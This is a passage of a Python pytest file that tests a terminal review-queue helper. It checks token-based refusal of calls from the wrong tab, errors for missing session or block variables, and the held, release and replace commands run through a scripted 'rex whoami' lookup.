    assert tab_file(env).read_text().strip() == TOKEN_HASH


def test_held_records_the_hash_of_the_waiting_tabs_token_beside_the_queue(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, **P_ENV)
    holding_three(workdir, env)
    tab_file(env).unlink()
    terminal = ScriptedTerminal(
        find_review_tab=None,
        send_notes_to_asker=None,
        pane_exists=True,
        open_review_tab="w9",
        place_tab_after_asker=None,
    )

    run(helper, held_argv(), env, terminal)

    assert tab_file(env).read_text().strip() == TOKEN_HASH


def forget_the_tab(env):
    tab_file(env).unlink()


def keep_the_tab(env):
    return None


@pytest.mark.parametrize(
    "argv",
    [
        pytest.param(lambda d: ["end", str(d), "abandoned"], id="end"),
        pytest.param(lambda d: ["show", str(d)], id="show"),
        pytest.param(lambda d: ["mark", str(d)], id="mark"),
    ],
)
@pytest.mark.parametrize(
    "token, tamper",
    [
        pytest.param(None, keep_the_tab, id="without_a_token"),
        pytest.param(WRONG_TOKEN, keep_the_tab, id="with_a_wrong_token"),
        pytest.param(TOKEN, forget_the_tab, id="with_no_tab_file_for_the_queue"),
    ],
)
def test_end_show_and_mark_refuse_a_call_that_is_not_from_the_queues_review_tab(
    helper, tmp_path, argv, token, tamper
):
    env = environment(tmp_path, REVIEW_TOKEN=token)
    directory = store(env, item(block="B7"), notes=f"# {THREAD}\nT1\n")
    tamper(env)
    terminal = ScriptedTerminal()

    got = run(helper, argv(directory), env, terminal)

    assert got == refused(NOT_THIS_TAB, 2, items=[item(block="B7")])


@pytest.mark.parametrize(
    "argv",
    [
        pytest.param(lambda d: ["edit", str(d), WRONG_TOKEN], id="edit"),
        pytest.param(lambda d: ["wait", str(d.parent), WRONG_TOKEN], id="wait"),
    ],
)
def test_edit_and_wait_refuse_a_wrong_token_without_running_vim(
    helper, tmp_path, workdir, argv
):
    env = environment(tmp_path)
    directory = store(env, first(workdir), notes=FIRST_NOTES)
    terminal = ScriptedTerminal()
    vim = ScriptedVim()

    got = run(helper, argv(directory), env, terminal, vim)

    assert got == refused(NOT_THIS_TAB, 2, items=[first(workdir)])


@pytest.mark.parametrize(
    "argv",
    [
        pytest.param(lambda d: ["edit", str(d), TOKEN], id="edit"),
        pytest.param(lambda d: ["wait", str(d.parent), TOKEN], id="wait"),
    ],
)
def test_edit_and_wait_refuse_a_queue_with_no_tab_file_without_running_vim(
    helper, tmp_path, workdir, argv
):
    env = environment(tmp_path)
    directory = store(env, first(workdir), notes=FIRST_NOTES)
    forget_the_tab(env)
    terminal = ScriptedTerminal()
    vim = ScriptedVim()

    got = run(helper, argv(directory), env, terminal, vim)

    assert got == refused(NOT_THIS_TAB, 2, items=[first(workdir)])


@pytest.mark.parametrize(
    "argv",
    [
        pytest.param(lambda d: ["edit", str(d)], id="edit"),
        pytest.param(lambda d: ["wait", str(d.parent)], id="wait"),
    ],
)
def test_edit_and_wait_in_the_old_form_without_a_token_are_a_usage_error(
    helper, tmp_path, workdir, argv
):
    env = environment(tmp_path)
    directory = store(env, first(workdir), notes=FIRST_NOTES)
    terminal = ScriptedTerminal()
    vim = ScriptedVim()

    got = run(helper, argv(directory), env, terminal, vim)

    assert replace(got, stderr="") == outcome(exit_code=2, items=[first(workdir)])


@pytest.mark.parametrize(
    "argv, env_overrides, stderr",
    [
        pytest.param(
            ["held"], {"REX_SESSION": None}, NO_SESSION, id="held_without_a_session"
        ),
        pytest.param(
            ["held"], {"REX_BLOCK": None}, NO_BLOCK, id="held_without_a_block"
        ),
        pytest.param(
            ["release", "2"],
            {"REX_BLOCK": None},
            NO_BLOCK,
            id="release_without_a_block",
        ),
        pytest.param(
            ["replace", "2", "b2.md"],
            {"REX_SESSION": None},
            NO_SESSION,
            id="replace_without_a_session",
        ),
        pytest.param(
            ["replace"],
            {"REX_SESSION": None},
            NO_SESSION,
            id="replace_is_refused_before_its_usage",
        ),
        pytest.param(
            ["release"],
            {"REX_BLOCK": None},
            NO_BLOCK,
            id="release_is_refused_before_its_usage",
        ),
        pytest.param(
            ["held", "x"],
            {"REX_BLOCK": None},
            NO_BLOCK,
            id="held_is_refused_before_its_arguments",
        ),
    ],
)
def test_held_release_and_replace_refuse_when_rex_whoami_fails_and_a_variable_is_unset(
    helper, tmp_path, workdir, argv, env_overrides, stderr
):
    env = environment(tmp_path, **{**P_ENV, **env_overrides})
    store(env, first(workdir), notes=FIRST_NOTES)
    store(env, p_second(workdir, **HELD), item_id="i2")
    terminal = ScriptedTerminal(
        whoami=helper.TerminalError("rex whoami failed: exit 1")
    )

    got = run(helper, argv, env, terminal, project=None)

    assert got == outcome(
        exit_code=1,
        stderr=stderr + "\n",
        terminal_calls=[WHOAMI_CALL],
        items=[first(workdir), p_second(workdir, **HELD)],
    )


def test_held_finds_its_session_and_pane_from_rex_whoami(helper, tmp_path, workdir):
    env = outside_rex_env(tmp_path)
    waiting_with_two_held(workdir, env)
    store(env, fourth(workdir, **HELD), item_id="i4")
    terminal = ScriptedTerminal(
        whoami=whoami_gives("S1", "B7"),
        find_review_tab=found_tab(helper),
        pane_exists=True,
    )

    got = run(helper, held_argv(), env, terminal)

    assert got == outcome(
        stdout=(
            f"2\twf-B: second\t{workdir / 'b.md'}\n3\twf-C: third\t{workdir / 'c.md'}\n"
        ),
        terminal_calls=[
            WHOAMI_CALL,
            FIND_CALL,
            ("pane_exists", "S1", "B7"),
            ("pane_exists", "S1", "B8"),
        ],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, **HELD),
            p_third(workdir, **HELD),
            fourth(workdir, **HELD),
        ],
    )


def test_release_finds_its_session_and_pane_from_rex_whoami(helper, tmp_path, workdir):
    env = outside_rex_env(tmp_path)
    waiting_with_two_held(workdir, env)
    terminal = ScriptedTerminal(
        whoami=whoami_gives("S1", "B7"),
        find_review_tab=found_tab(helper),
        pane_exists=True,
    )

    got = run(helper, release_argv("3"), env, terminal)

    assert got == outcome(
        stdout="review: released 3\n",
        terminal_calls=[WHOAMI_CALL, FIND_CALL, ("pane_exists", "S1", "B7")],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, **HELD),
            p_third(workdir, state="queued", held_for="wf-A: first"),
        ],
    )


def test_replace_finds_its_session_and_pane_from_rex_whoami(helper, tmp_path, workdir):
    env = outside_rex_env(tmp_path)
    waiting_with_two_held(workdir, env)
    terminal = ScriptedTerminal(
        whoami=whoami_gives("S1", "B7"),
        find_review_tab=found_tab(helper),
        pane_exists=True,
    )

    got = run(helper, replace_argv("2", "b2.md"), env, terminal)

    assert got == outcome(
        stdout="review: replaced 2\n",
        terminal_calls=[WHOAMI_CALL, FIND_CALL, ("pane_exists", "S1", "B7")],
        items=[
            first(workdir, state="submitted"),
            p_second(
                workdir,
                state="queued",
                held_for="wf-A: first",
                file=str(workdir / "b2.md"),
            ),
            p_third(workdir, **HELD),
        ],
    )
